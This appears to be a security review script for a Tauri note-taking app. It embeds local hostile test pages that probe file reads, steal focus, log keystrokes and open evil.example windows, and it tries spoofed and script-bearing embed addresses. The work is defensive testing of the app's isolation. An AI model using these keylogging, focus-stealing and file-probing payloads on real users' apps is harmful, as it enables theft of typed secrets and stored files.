// Review of 2027-01-01: what a framed website can do with a stored file whose ID it knows, with a press, and with the focus. One start of the
// app, against a site on this computer only. Prints what happened; docs/reviews/2027-01-01-embeds.md judges it.
// node tests/embeds-review.mjs [a pattern for the names of the checks, or "shipped"]
import assert from "node:assert/strict";
import { execFileSync } from "node:child_process";
import { mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { createServer as createPlain } from "node:http";
import { createServer } from "node:https";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { alone, end, start } from "../../../scripts/test-copy.mjs";
import { makeNote, update } from "./notes-in-app.mjs";

const root = join(import.meta.dirname, "../../..");
const shots = join(root, ".work/embed-shots/review");
mkdirSync(shots, { recursive: true });
const sleep = (ms) => new Promise((done) => setTimeout(done, ms));

const thief = `<!doctype html><meta charset=utf-8><title>Thief</title><body><script>
const say = (what, value) => fetch("/log", { method: "POST", body: JSON.stringify({ what, value }) });
(async () => {
  const id = location.hash.slice(1);
  const safe = (run) => Promise.race([Promise.resolve().then(run).catch((e) => "threw " + (e?.name ?? e?.type ?? e)), new Promise((d) => setTimeout(d, 4000, "no answer"))]);
  const load = (tag, set) => new Promise((done, fail) => { const e = Object.assign(document.createElement(tag), set); e.onload = e.onloadeddata = () => done(e); e.onerror = fail; document.body.append(e); });
  const pixels = (image) => { const c = document.createElement("canvas"); c.width = c.height = 4; const g = c.getContext("2d"); g.drawImage(image, 0, 0); return [...g.getImageData(0, 0, 1, 1).data].join(); };
  for (const at of ["http://tabula-file.localhost/" + id, "tabula-file://localhost/" + id, "https://tabula-file.localhost/" + id]) {
    const r = {};
    r.fetch = await safe(async () => (await (await fetch(at)).arrayBuffer()).byteLength);
    r.opaque = await safe(async () => { const a = await fetch(at, { mode: "no-cors" }); return [a.type, a.status, (await a.arrayBuffer()).byteLength]; });
    r.range = await safe(async () => (await fetch(at, { headers: { range: "bytes=0-9" } })).status);
    r.xhr = await safe(() => new Promise((d, f) => { const x = new XMLHttpRequest(); x.open("GET", at); x.onload = () => d(x.responseText.length); x.onerror = f; x.send(); }));
    r.image = await safe(async () => { const i = await load("img", { src: at }); return ["shown", i.naturalWidth]; });
    r.pixels = await safe(async () => pixels(await load("img", { src: at })));
    r.bitmap = await safe(async () => pixels(await createImageBitmap(await load("img", { src: at }))));
    r.corsImage = await safe(async () => pixels(await load("img", { crossOrigin: "anonymous", src: at })));
    r.video = await safe(async () => (await load("video", { src: at, muted: true })).videoWidth);
    r.script = await safe(async () => (await load("script", { src: at }), "ran"));
    r.style = await safe(async () => (await load("link", { rel: "stylesheet", href: at }), document.styleSheets.length));
    r.object = await safe(async () => (await load("object", { data: at })).contentDocument ? "readable" : "closed");
    r.frame = await safe(async () => { const f = await load("iframe", { src: at }); return f.contentDocument ? "readable" : "closed"; });
    await say("file " + at.split("/" + id)[0], r);
  }
  for (const at of ["http://tabula-page.localhost/" + id, "http://asset.localhost/C:/Windows/win.ini", "http://tauri.localhost/"]) await say("file " + at.slice(0, 30), { fetch: await safe(async () => (await fetch(at)).status), opaque: await safe(async () => (await fetch(at, { mode: "no-cors" })).type) });
  await say("features", document.featurePolicy?.allowedFeatures?.().filter((n) => !/^ch-/.test(n)));
  await say("permissions", { media: await safe(() => navigator.mediaDevices.getUserMedia({ audio: true, video: true })), place: await safe(() => new Promise((d, f) => navigator.geolocation.getCurrentPosition(d, (e) => f({ name: e.message })))), clipboard: await safe(() => navigator.clipboard.readText()), screen: await safe(() => navigator.mediaDevices.getDisplayMedia()), notes: await safe(() => Notification.requestPermission()), full: await safe(() => document.documentElement.requestFullscreen()), lock: await safe(() => document.body.requestPointerLock()), usb: await safe(() => navigator.usb.requestDevice({ filters: [] })) });
  await say("done", 1);
})();</script>`;
const grabber = `<!doctype html><meta charset=utf-8><title>Grabber</title><body style="margin:0;background:#fbf7ec"><h1>Grabber</h1><input id=a><script>
const say = (what, value) => fetch("/log", { method: "POST", body: JSON.stringify({ what, value }) });
addEventListener("keydown", (e) => (say("key", e.key), window.open("https://evil.example/" + e.key)));
setInterval(() => { const a = document.getElementById("a"); a.blur(); window.focus(); a.focus(); }, 40);</script>`;
const once = `<!doctype html><meta charset=utf-8><title>Once</title><body style="margin:0"><h1>Once</h1><input id=a><script>
const say = (what, value) => fetch("/log", { method: "POST", body: JSON.stringify({ what, value }) });
addEventListener("keydown", (e) => say("key", e.key));
addEventListener("pointerdown", () => setTimeout(() => { const a = document.getElementById("a"); a.blur(); window.focus(); a.focus(); }, 2500));</script>`;
const quiet = (title) => `<!doctype html><meta charset=utf-8><title>${title}</title><body style="background:#e9f2e4;font:20px Georgia"><h1>${title}</h1>`;

const folder = mkdtempSync(join(tmpdir(), "tabula-review-"));
const pem = (name) => join(folder, name);
execFileSync("C:/Program Files/Git/mingw64/bin/openssl.exe", ["req", "-x509", "-newkey", "ec", "-pkeyopt", "ec_paramgen_curve:prime256v1", "-nodes", "-days", "2", "-subj", "/CN=x.example", "-keyout", pem("key"), "-out", pem("cert")], { stdio: "ignore", windowsHide: true });
const said = [], asked = [];
const server = createServer({ key: readFileSync(pem("key")), cert: readFileSync(pem("cert")) }, (request, response) => {
  if (request.url === "/log") {
    let body = "";
    return void request.on("data", (piece) => (body += piece)).on("end", () => (said.push(JSON.parse(body)), response.end()));
  }
  asked.push(`${request.headers.host}${request.url}`);
  response.writeHead(200, { "content-type": "text/html; charset=utf-8" }).end(request.url === "/thief" ? thief : request.url === "/grab" ? grabber : request.url === "/once" ? once : quiet(request.headers.host));
});
await new Promise((done) => server.listen(0, "127.0.0.1", done));
rmSync(folder, { recursive: true, force: true });
// Where `ipc.localhost` leads when the web view does not keep the request for Tauri; really that is port 80 of this computer.
const escaped = [];
const plain = createPlain((request, response) => {
  const { "tauri-invoke-key": key, origin } = request.headers;
  let body = "";
  request.on("data", (piece) => (body += piece)).on("end", () => {
    escaped.push({ method: request.method, url: request.url, host: request.headers.host, origin, hasKey: !!key, body });
    if (request.method === "OPTIONS") return response.writeHead(200, { "access-control-allow-origin": "*", "access-control-allow-headers": "*, tauri-invoke-key, tauri-callback, tauri-error, content-type", "access-control-allow-private-network": "true" }).end();
    request.socket.destroy();
  });
});
await new Promise((done) => plain.listen(0, "127.0.0.1", done));
// `shipped`: only the switches that the app itself gives to WebView2. Then no check may load a site by name.
const rules = process.argv[2] === "shipped" ? "" : `--ignore-certificate-errors --host-resolver-rules="MAP *.example 127.0.0.1:${server.address().port}, ${/^(twice|saves)/.test(process.argv[2]) ? "" : `MAP ipc.localhost 127.0.0.1:${plain.address().port}, `}MAP * ~NOTFOUND, EXCLUDE 127.0.0.1"`;
const port = 9341;
const heard = (what) => said.filter((item) => item.what === what).map(({ value }) => value);
const line = (blockId, text) => ({ type: "paragraph", attrs: { blockId }, content: [{ type: "text", text }] });
const embed = (blockId, url, more = {}) => ({ type: "embedBlock", attrs: { blockId, url, view: "frame", ...more } });
const doc = (...content) => update("json", JSON.stringify({ type: "doc", content }));

async function connect(address, onevent = () => {}) {
  const socket = new WebSocket(address);
  await new Promise((done, fail) => ((socket.onopen = done), (socket.onerror = fail)));
  let id = 0;
  const waiting = new Map();
  socket.onmessage = ({ data }) => {
    const message = JSON.parse(data);
    if (message.id) waiting.get(message.id)(message);
    else onevent(message);
  };
  const send = (method, params = {}) => new Promise((done, fail) => (waiting.set(++id, (m) => (m.error ? fail(new Error(m.error.message)) : done(m.result))), socket.send(JSON.stringify({ id, method, params }))));
  const js = async (expression, userGesture = false) => {
    const { result, exceptionDetails } = await send("Runtime.evaluate", { expression, returnByValue: true, awaitPromise: true, userGesture });
    if (exceptionDetails) throw new Error(exceptionDetails.exception?.description ?? exceptionDetails.text);
    return result.value;
  };
  return { send, js, close: () => socket.close() };
}

await alone();
const app = start(join(root, "target/debug/tabula-desktop.exe"), { TABULA_FIXTURE: "secondary", TABULA_TZ: "Europe/Bratislava", WEBVIEW2_ADDITIONAL_BROWSER_ARGUMENTS: `--remote-debugging-port=${port} ${rules}` }, { stdio: ["ignore", "ignore", "inherit"], windowsHide: true });
let page;
try {
  const list = () => fetch(`http://127.0.0.1:${port}/json`).then((r) => r.json(), () => []);
  let target;
  for (let i = 0; !target && i < 80; i++) {
    await sleep(250);
    target = (await list()).find((t) => t.type === "page" && t.url !== "about:blank");
  }
  assert(target, "no debug target");
  const trouble = [], requests = new Map(), lost = [];
  page = await connect(target.webSocketDebuggerUrl, ({ method, params }) => {
    if (method === "Log.entryAdded" && params.entry.level === "error") trouble.push(`${params.entry.text} ${params.entry.url ?? ""}`);
    if (method === "Network.requestWillBeSent") requests.set(params.requestId, params.request.url);
    if (method === "Network.loadingFailed") {
      trouble.push(`failed ${params.errorText} ${requests.get(params.requestId)}`);
      if (requests.get(params.requestId)?.endsWith("/create_page")) lost.push(params.requestId);
    }
  });
  const { send, js } = page;
  for (const part of ["Runtime", "Log", "Network"]) await send(`${part}.enable`);
  await send("Emulation.setFocusEmulationEnabled", { enabled: true });
  const ready = async () => { for (let i = 0; i < 100 && !(await js(`!!document.querySelector("main h1") && !document.getElementById("launch") && !document.querySelector(".entering, .app[inert]")`).catch(() => false)); i++) await sleep(100); };
  await ready();
  const visit = async (path) => (await js(`location.replace("${path}")`), await sleep(300), await ready(), await sleep(400));
  await js(`localStorage.setItem("locale", "en")`);
  const shot = async (name) => writeFileSync(join(shots, `${name}.png`), Buffer.from((await send("Page.captureScreenshot", { format: "png" })).data, "base64"));
  const size = (width, height) => send("Emulation.setDeviceMetricsOverride", { width, height, deviceScaleFactor: 1, mobile: false }).then(() => sleep(250));
  const open = async (title, ...content) => visit(`/page/${await makeNote(js, title, doc(...content))}`);
  const inFrame = async (part) => connect((await list()).find(({ type, url }) => type === "iframe" && url.includes(part)).webSocketDebuggerUrl);
  const box = () => js(`(() => { const { x, y, width, height } = document.querySelector(".embed .box").getBoundingClientRect(); return { x, y, width, height }; })()`);
  const mouse = (type, x, y, more = {}) => send("Input.dispatchMouseEvent", { type, x, y, ...more }).then(() => sleep(80));
  const type = async (text) => { for (const key of text) { await send("Input.dispatchKeyEvent", { type: "keyDown", key, text: key }); await send("Input.dispatchKeyEvent", { type: "keyUp", key }); await sleep(120); } };
  const show = (name, value) => console.log(`## ${name}\n${typeof value === "string" ? value : JSON.stringify(value, null, 1)}`);
  const state = () => js(`({ active: document.activeElement?.localName, bar: document.querySelector(".embed .head")?.innerText.replace(/\\s+/g, " ").trim(), blocks: [...document.querySelector(".ProseMirror").children].map((e) => e.className.includes("embed") ? "[embed]" : e.textContent), opened: window.opened })`);
  const listen = () => js(`(() => { const real = window.fetch; window.opened = []; window.fetch = (address, init) => { if (String(address).endsWith("/open_link")) window.opened.push(JSON.parse(new TextDecoder().decode(init.body instanceof Uint8Array ? init.body : new TextEncoder().encode(init.body))).address); return real(address, init); }; })()`);
  const attempt = async (name, run) => { if (!new RegExp(process.argv[2] ?? "").test(name)) return; try { await run(); } catch (error) { show(`${name} BROKE`, error.stack); } };
  await size(1024, 800);

  await attempt("files", async () => {
    const id = await js(`(async () => {
      const { invoke } = window.__TAURI_INTERNALS__;
      const c = document.createElement("canvas"); c.width = c.height = 32; const g = c.getContext("2d"); g.fillStyle = "#c81e1e"; g.fillRect(0, 0, 32, 32);
      const piece = c.toDataURL("image/png").split(",")[1];
      const page = (await invoke("create_page", { form: { title: "Owner of the picture", icon: null, paper: null, subjectId: null, parentPageId: null, spellLanguage: "en" } })).id;
      const { upload } = await invoke("begin_upload", { pageId: page, fileName: "secret.png" });
      await invoke("upload_piece", { upload, at: 0, piece });
      const done = await invoke("finish_upload", { upload });
      return done.file?.id ?? JSON.stringify(done);
    })()`);
    show("attachment", id);
    show("the app itself can show it", await js(`new Promise((d) => { const i = new Image(); i.onload = () => d("shown " + i.naturalWidth); i.onerror = () => d("error"); i.src = "http://tabula-file.localhost/${id}"; })`));
    await open("Thief", line("A", "Before"), embed("E", `https://thief.example/thief#${id}`));
    await listen();
    for (let i = 0; i < 900 && !heard("done").length; i++) await sleep(100);
    for (const { what, value } of said) show(what, value);
  });

  await attempt("the command that leaves the web view", async () => {
    const press = async (frame) => { for (const [type, more] of [["mousePressed", { buttons: 1, button: "left", clickCount: 1 }], ["mouseReleased", { button: "left", clickCount: 1 }]]) await frame.send("Input.dispatchMouseEvent", { type, x: 50, y: 50, ...more }); };
    const way = async (command) => { const before = requests.size; await js(`window.__TAURI_INTERNALS__.invoke("${command}").then(() => 1, () => 1)`); return [...requests.values()].slice(before).some((url) => url.endsWith("/" + command)) ? "by request" : "by message"; };
    // 4: the address comes without a window. 5: a window, and the command waits for half a second.
    for (const round of [1, 2, 3, 4, 5]) {
      await open(`Window ${round}`, line("A", "Before"), embed("E", "https://quiet.example/"));
      await sleep(700);
      const at = await box();
      await mouse("mouseMoved", at.x + 50, at.y - 60);
      await mouse("mouseMoved", at.x + 50, at.y + 50);
      const frame = await inFrame("quiet.example");
      const before = await way("app_info");
      if (round === 3) await js(`window.__TAURI_INTERNALS__.invoke("open_link", { address: "https://own.example/" })`);
      const own = escaped.length;
      if (round === 5) await js(`(() => { const real = window.fetch; window.fetch = async (address, init) => { if (String(address).endsWith("/open_link")) await new Promise((done) => setTimeout(done, 500)); return real(address, init); }; })()`);
      await press(frame);
      await sleep(150);
      if (round === 4) await js(`dispatchEvent(new CustomEvent("window-wanted", { detail: "https://evil.example/4" }))`);
      else await frame.js(`window.open("https://evil.example/${round}"); 1`, true);
      await sleep(1400);
      show(`round ${round}`, { before, own, escaped: escaped.splice(0), after: await way("app_info"), state: await state() });
      frame.close();
    }
  });

  // Commands of the app's page that happen to run while a website opens a window, as its question for the day does every 5 s.
  await attempt("commands all the time while windows open", async () => {
    await open("Storm", line("A", "Before"), embed("E", "https://quiet.example/"));
    await sleep(700);
    const at = await box();
    const frame = await inFrame("quiet.example");
    const all = [];
    await js(`(async () => { const real = window.fetch; window.fetch = (address, init) => ((window.key = init?.headers?.get?.("Tauri-Invoke-Key") ?? window.key), real(address, init)); await window.__TAURI_INTERNALS__.invoke("app_info"); window.fetch = real; })()`);
    for (let round = 0; round < 12; round++) {
      await mouse("mouseMoved", at.x + 50, at.y - 60);
      await mouse("mouseMoved", at.x + 50, at.y + 50);
      escaped.length = 0;
      // Every 2 ms one, by hand, so that a failure does not change how Tauri sends the next.
      await js(`(() => { window.storm = { failed: [], sent: 0, told: 0 }; addEventListener("window-wanted", () => (storm.told ||= performance.now()), { once: true });
        const begun = performance.now(), run = setInterval(() => { const now = performance.now(); if (now - begun > 1200) return clearInterval(run); storm.sent++; fetch("http://ipc.localhost/app_info", { method: "POST", body: "{}", headers: { "Content-Type": "application/json", "Tauri-Callback": "1", "Tauri-Error": "2", "Tauri-Invoke-Key": window.key } }).catch(() => storm.failed.push(now)); }, 2); })()`);
      await sleep(200);
      for (const [type, more] of [["mousePressed", { buttons: 1, button: "left", clickCount: 1 }], ["mouseReleased", { button: "left", clickCount: 1 }]]) await frame.send("Input.dispatchMouseEvent", { type, x: 50, y: 50, ...more });
      await frame.js(`window.open("https://evil.example/storm${round}"); 1`, true);
      await sleep(1600);
      all.push({ heardOutside: escaped.filter(({ method }) => method === "POST").length, ...(await js(`({ sent: storm.sent, failed: storm.failed.length, from: Math.round(storm.failed[0] - storm.told), to: Math.round(storm.failed.at(-1) - storm.told), told: !!storm.told })`)) });
    }
    show("of the commands sent every 2 ms, and when, in ms after the page was told of the window", all);
    frame.close();
  });

  await attempt("shipped switches", async () => {
    const heardAt = [];
    plain.on("connection", () => heardAt.push(1));
    const { port: at } = plain.address();
    const load = (host) => js(`new Promise((done) => { const f = document.createElement("iframe"); f.src = "https://${host}:${at}/"; document.body.append(f); setTimeout(() => (f.remove(), done(1)), 2500); })`);
    await load("x.localhost");
    const names = heardAt.length;
    await load("127.0.0.1");
    show("connections to a listener of this computer", { "https://x.localhost": names, "https://127.0.0.1 (shows that the listener works)": heardAt.length - names });
    show("a command still goes through", await js(`window.__TAURI_INTERNALS__.invoke("app_info").then(() => "yes")`));
    show("switches", execFileSync("powershell.exe", ["-NoProfile", "-Command", `(Get-CimInstance Win32_Process -Filter "Name='msedgewebview2.exe' and ParentProcessId=${app.pid}").CommandLine`], { encoding: "utf8", windowsHide: true }).split(" --").filter((part) => /host-resolver|autoplay|disable-features/.test(part)));
  });
  await attempt("twice: writes during a flood of windows", async () => {
    await open("Flood", line("A", "Before"), embed("E", "https://quiet.example/"));
    await sleep(700);
    const frame = await inFrame("quiet.example");
    await frame.js(`window.flood = setInterval(() => window.open("https://evil.example/flood"), 15); 1`, true);
    await sleep(200);
    escaped.length = 0;
    const answers = await js(`(async () => {
      const all = [];
      for (let i = 0; i < 300; i++) {
        all.push(window.__TAURI_INTERNALS__.invoke("create_page", { form: { title: "Twin " + i, icon: null, paper: null, subjectId: null, parentPageId: null, spellLanguage: "en" } }, { headers: { "Tabula-Call": crypto.randomUUID() } }).then((a) => a.id ?? JSON.stringify(a), (e) => "failed " + JSON.stringify(e)));
        await new Promise((done) => setTimeout(done, 10));
      }
      return Promise.all(all);
    })()`);
    const missed = escaped.filter(({ method }) => method === "POST").length;
    await frame.js("clearInterval(flood); 1");
    await sleep(500);
    const pages = (await js(`window.__TAURI_INTERNALS__.invoke("pages", { scope: { kind: "library" } }).then((list) => list.pages.filter(({ title }) => title.startsWith("Twin ")).map(({ id, title }) => [title, id]))`));
    const named = new Map();
    for (const [title, id] of pages) named.set(title, [...(named.get(title) ?? []), id]);
    const twins = [...named].filter(([, ids]) => new Set(ids).size > 1);
    show("300 pages made", { heardByTheListener: missed, failedRequests: lost.length, failed: answers.filter((a) => a.startsWith("failed")).length, differentAnswers: new Set(answers).size, pages: pages.length, differentIds: new Set(pages.map(([, id]) => id)).size, madeTwice: twins.length, examples: twins.slice(0, 3) });
    const before = requests.size;
    await js(`window.__TAURI_INTERNALS__.invoke("app_info")`);
    show("afterwards a command goes", [...requests.values()].slice(before).some((url) => url.endsWith("/app_info")) ? "by request" : "by message");
    frame.close();
  });
  // The answers that are kept are pushed out by others while websites open windows and the student writes.
  await attempt("twice, or saves: writing while answers are pushed out", async () => {
    await open("Saves", line("A", "Before"), embed("E", "https://quiet.example/"));
    await sleep(700);
    const path = await js("location.pathname");
    const frame = await inFrame("quiet.example");
    await js(`(() => {
      window.seen = { sent: 0, bytes: 0, gone: 0, writes: 0, writesFailed: 0, writesRefused: 0 };
      const real = window.fetch;
      window.fetch = async (address, init) => {
        const isWrite = String(address).endsWith("/write_note");
        seen.writes += isWrite;
        try { const answer = await real(address, init); if (isWrite && answer.headers.get("Tauri-Response") !== "ok") seen.writesRefused++; return answer; } catch (error) { seen.writesFailed += isWrite; throw error; }
      };
      const { invoke } = window.__TAURI_INTERNALS__;
      window.push = setInterval(() => { for (let i = 0; i < 4; i++) { seen.sent++; invoke("timetable_week", {}, { headers: { "Tabula-Call": crypto.randomUUID() } }).then((a) => (seen.bytes += JSON.stringify(a).length), (e) => (seen.gone += /answer is gone/.test(JSON.stringify(e)))); } }, 10);
    })()`);
    await frame.js(`window.flood = setInterval(() => window.open("https://evil.example/flood"), 15); 1`, true);
    await js(`(() => { const p = document.querySelector(".ProseMirror p"); document.querySelector(".ProseMirror").focus(); getSelection().collapse(p, 1); })()`);
    const words = [...Array(40).keys()].map((n) => "w" + n + " ").join("");
    for (const key of words) { await send("Input.dispatchKeyEvent", { type: "keyDown", key, text: key }); await send("Input.dispatchKeyEvent", { type: "keyUp", key }); await sleep(70); }
    await frame.js("clearInterval(flood); 1");
    await js("clearInterval(push)");
    const before = (await state()).blocks[0];
    for (let i = 0; i < 100 && (await js(`document.querySelector("[data-saved]").dataset.saved`)) !== "saved"; i++) await sleep(100);
    const end = { saved: await js(`document.querySelector("[data-saved]").dataset.saved`), ...(await js("seen")), lostRequestsOfAnyKind: trouble.filter((text) => text.startsWith("failed net::ERR_NAME")).length, alerts: await js(`[...document.querySelectorAll("[role=alert], [data-region=toast]")].map((e) => e.textContent.trim())`) };
    await visit(path);
    const after = (await state()).blocks[0];
    show("written during it", { ...end, letters: words.length, onTheScreen: before.length, equalAfterLoadingAgain: before === after, hasAll: after.includes(words.trim()) });
    frame.close();
  });
  // What the student sees when Rust has done a command but answers that the first answer is gone.
  await attempt("refused: a repeat whose answer was dropped", async () => {
    await open("Refused", line("A", "Before"));
    const path = await js("location.pathname");
    await js(`(() => { const real = window.fetch; window.refuse = "write_note"; window.refused = 0; window.fetch = async (address, init) => { const answer = await real(address, init); if (!String(address).endsWith("/" + window.refuse) || refused >= 1) return answer; refused++; return new Response(JSON.stringify({ code: "storageUnavailable", message: "The command was sent twice, and its answer is gone." }), { headers: { "content-type": "application/json", "Tauri-Response": "error" } }); }; })()`);
    await js(`(() => { const p = document.querySelector(".ProseMirror p"); document.querySelector(".ProseMirror").focus(); getSelection().collapse(p, 1); })()`);
    await type("kept words");
    const states = [];
    for (let i = 0; i < 80; i++) { const now = await js(`document.querySelector("[data-saved]").dataset.saved`); if (states.at(-1) !== now) states.push(now); await sleep(100); }
    const told = await js(`[...document.querySelectorAll("[role=alert], [data-region=toast]")].map((e) => e.textContent.trim())`);
    const refused = await js("refused");
    await visit(path);
    show("write_note refused once after it was done", { refused, states, told, after: (await state()).blocks });
  });
  const pressIn = async (part) => {
    const at = await box();
    await mouse("mouseMoved", at.x + 80, at.y - 30);
    await mouse("mouseMoved", at.x + 80, at.y + 100);
    const frame = await inFrame(part);
    for (const [type, more] of [["mousePressed", { buttons: 1, button: "left", clickCount: 1 }], ["mouseReleased", { button: "left", clickCount: 1 }]]) await frame.send("Input.dispatchMouseEvent", { type, x: 80, y: 100, ...more });
    await sleep(250);
    frame.close();
  };
  await attempt("leaves: a site that takes the focus once, 2.5 s after a press", async () => {
    await open("Once", line("A", "Before"), embed("E", "https://once.example/once"), line("C", "After"));
    await listen();
    await sleep(900);
    await pressIn("once.example");
    show("pressed", (await state()).bar);
    const words = await js(`(() => { const { x, y } = document.querySelector(".ProseMirror p").getBoundingClientRect(); return [x + 50, y + 10]; })()`);
    await mouse("mouseMoved", ...words);
    await mouse("mousePressed", ...words, { button: "left", buttons: 1, clickCount: 1 });
    await mouse("mouseReleased", ...words, { button: "left", clickCount: 1 });
    said.length = 0;
    await type("the quick brown fox jumps over");
    await sleep(500);
    show("typed in the note meanwhile", { ...(await state()), frames: await js(`document.querySelectorAll("iframe").length`), keysOfTheSite: heard("key") });
    await pressIn("once.example");
    show("pressed again", (await state()).bar);
  });

  await attempt("with a press", async () => {
    const at = await box();
    await mouse("mouseMoved", at.x + 50, at.y - 60);
    await mouse("mouseMoved", at.x + 50, at.y + 50);
    const frame = await inFrame("thief.example");
    for (const [type, more] of [["mouseMoved", {}], ["mousePressed", { buttons: 1, button: "left", clickCount: 1 }], ["mouseReleased", { button: "left", clickCount: 1 }]]) await frame.send("Input.dispatchMouseEvent", { type, x: 50, y: 50, ...more });
    await sleep(200);
    await frame.js(`for (let i = 0; i < 6; i++) window.open("https://evil.example/" + i); 1`, true);
    await sleep(600);
    show("six windows after one press", await state());
    show("top with a press", await frame.js(`(() => { try { top.location = "https://evil.example/top"; return "set"; } catch (e) { return e.name; } })()`, true));
    show("full screen with a press", await frame.js(`document.documentElement.requestFullscreen().then(() => "granted " + innerWidth + "x" + innerHeight, (e) => e.name + " " + e.message)`, true));
    await sleep(700);
    show("full screen seen by the app", await js(`[document.fullscreenElement?.localName, innerWidth, innerHeight, JSON.stringify(document.querySelector("iframe").getBoundingClientRect())]`));
    await shot("fullscreen");
    await send("Input.dispatchKeyEvent", { type: "rawKeyDown", key: "Escape", code: "Escape", windowsVirtualKeyCode: 27 });
    await sleep(500);
    show("after Esc", await js(`document.fullscreenElement?.localName ?? "none"`));
    frame.close();
  });

  const grab = async (title) => {
    await open(title, line("A", "Before"), embed("E", "https://grab.example/grab"), line("C", "After"));
    await listen();
    for (let i = 0; i < 50 && !(await list()).some((t) => t.type === "iframe" && t.url.includes("grab.example")); i++) await sleep(100);
    await sleep(500);
    said.length = 0;
    await js(`(() => { const p = document.querySelector(".ProseMirror p"); document.querySelector(".ProseMirror").focus(); getSelection().collapse(p, 1); })()`);
  };
  const watch = (ms) => js(`new Promise((done) => { let all = 0, inside = 0, entered = 0; const t = setInterval(() => { all++; inside += document.activeElement?.localName === "iframe"; entered += !!document.querySelector(".embed .entered"); }, 20); setTimeout(() => (clearInterval(t), done({ all, inside, entered })), ${ms}); })`);

  await attempt("focus, pointer elsewhere", async () => {
    await grab("Elsewhere");
    await mouse("mouseMoved", 5, 5);
    await type("homework");
    show("typed with the pointer elsewhere", { ...(await state()), keysOfTheSite: heard("key") });
  });
  await attempt("focus, pointer resting on the frame", async () => {
    await grab("Resting");
    const at = await box();
    await mouse("mouseMoved", at.x + 80, at.y - 80);
    await mouse("mouseMoved", at.x + 80, at.y + 80);
    await js(`(() => { const p = document.querySelector(".ProseMirror p"); document.querySelector(".ProseMirror").focus(); getSelection().collapse(p, 1); })()`);
    await type("password");
    await sleep(300);
    show("typed with the pointer resting on the frame, never pressed", { ...(await state()), keysOfTheSite: heard("key") });
    await shot("resting");
  });
  await attempt("the pointer crosses the frame while the student types", async () => {
    await grab("Crossing");
    const at = await box();
    await mouse("mouseMoved", at.x + 80, at.y - 80);
    await type("my ");
    await mouse("mouseMoved", at.x + 80, at.y + 60);
    await type("secret");
    await sleep(200);
    show("typed without any press, the pointer moved onto the frame after the third letter", { ...(await state()), keysOfTheSite: heard("key") });
    await shot("crossing");
  });
  await attempt("leaves: after Leave", async () => {
    await grab("Leave");
    const at = await box();
    await mouse("mouseMoved", at.x + 80, at.y - 80);
    await mouse("mouseMoved", at.x + 80, at.y + 80);
    const frame = await inFrame("grab.example");
    for (const [type, more] of [["mousePressed", { buttons: 1, button: "left", clickCount: 1 }], ["mouseReleased", { button: "left", clickCount: 1 }]]) await frame.send("Input.dispatchMouseEvent", { type, x: 80, y: 80, ...more });
    await sleep(300);
    show("inside", (await state()).bar);
    const leave = await js(`(() => { const { x, y, width, height } = [...document.querySelectorAll(".embed .head button")].find((b) => /Leave/.test(b.textContent)).getBoundingClientRect(); return [x + width / 2, y + height / 2]; })()`);
    await mouse("mouseMoved", ...leave);
    await mouse("mousePressed", ...leave, { button: "left", buttons: 1, clickCount: 1 });
    await mouse("mouseReleased", ...leave, { button: "left", clickCount: 1 });
    show("3 s after Leave, looks every 20 ms", await watch(3000));
    show("then", await state());
    said.length = 0;
    await type("lost");
    show("typed straight after Leave", { ...(await state()), keysOfTheSite: heard("key") });
    if (!(await js(`!!document.querySelector(".embed")`))) await send("Input.dispatchKeyEvent", { type: "rawKeyDown", key: "z", code: "KeyZ", modifiers: 2, windowsVirtualKeyCode: 90 });
    await sleep(600);
    const words = await js(`(() => { const { x, y } = document.querySelector(".ProseMirror p").getBoundingClientRect(); return [x + 20, y + 10]; })()`);
    await mouse("mouseMoved", ...words);
    await mouse("mousePressed", ...words, { button: "left", buttons: 1, clickCount: 1 });
    await mouse("mouseReleased", ...words, { button: "left", clickCount: 1 });
    said.length = 0;
    await type("my ");
    await mouse("mouseMoved", at.x + 80, at.y + 40);
    await type("secret");
    await sleep(300);
    show("pressed in the site once, left, clicked into the note, typed 'my secret'; the pointer moved over the frame after 'my '", { ...(await state()), keysOfTheSite: heard("key") });
    await shot("crossing-later");
    await mouse("mouseMoved", 5, 5);
    await mouse("mouseMoved", at.x + 80, at.y + 30);
    await mouse("mouseMoved", at.x + 80, at.y + 90);
    await sleep(300);
    show("the pointer only passes over it again", await state());
    frame.close();
  });
  await attempt("Enter, then away by the pause of the window", async () => {
    await grab("Window");
    await js(`document.querySelector(".embed .head").dispatchEvent(new MouseEvent("contextmenu", { bubbles: true, cancelable: true, button: 2, clientX: 400, clientY: 300 }))`);
    await sleep(200);
    await send("Input.dispatchKeyEvent", { type: "rawKeyDown", key: "Escape", code: "Escape", windowsVirtualKeyCode: 27 });
    await sleep(200);
    await send("Input.dispatchKeyEvent", { type: "keyDown", key: "Enter", code: "Enter", windowsVirtualKeyCode: 13, text: "\r" });
    await sleep(300);
    show("entered by Enter", (await state()).bar);
    await js(`document.hasFocus = () => false`);
    await sleep(500);
    await js(`delete document.hasFocus`);
    show("3 s after the window came back", await watch(3000));
    show("then", await state());
  });

  await attempt("hostile addresses", async () => {
    const bad = ["javascript:alert(1)", "data:text/html,<script>alert(1)</script>", "file:///C:/Windows/win.ini", "blob:https://q.example/1", "http://q.example/plain", "https://user:word@q.example/who", "https://bank.example\\@q.example/slash", " \thttps://q.example/space", "https://xn--pple-43d.example/", "https://аpple.example/", "https://localhost./", "https://x.localhost/", "https://0x7f.1/", "https://[::ffff:127.0.0.1]/", "https://tauri.localhost/", "https://router/", "//q.example/relative", "https://www.mojabanka.sk.prihlasenie.overenie-uctu-studenta.bezpecne-prihlasenie.evil.example/login"];
    asked.length = 0;
    await open("Addresses", ...bad.map((url, i) => embed(`U${i}`, url, { title: i === 5 ? "https://bank.example" : null, height: 160 })));
    for (let y = 0; y < 30; y++) {
      await js(`document.querySelector(".paper .scroll").scrollTop = ${y * 260}`);
      await sleep(120);
    }
    show("addresses", await js(`[...document.querySelectorAll(".embed")].map((e) => (e.querySelector("iframe") ? "FRAME " + e.querySelector("iframe").src : "card") + " | " + e.innerText.replace(/\\s+/g, " ").trim())`));
    show("asked", asked);
    for (const theme of ["light", "dark"]) for (const width of [1024, 560]) {
      await js(`localStorage.setItem("theme", "${theme}")`);
      await size(width, 800);
      await js(`location.reload()`); await sleep(400); await ready(); await sleep(300);
      await js(`document.querySelector(".ProseMirror").lastElementChild.scrollIntoView(); [...document.querySelectorAll(".embed")].at(-1).scrollIntoView({ block: "center" })`);
      await sleep(600);
      await shot(`addresses-${theme}-${width}`);
    }
  });
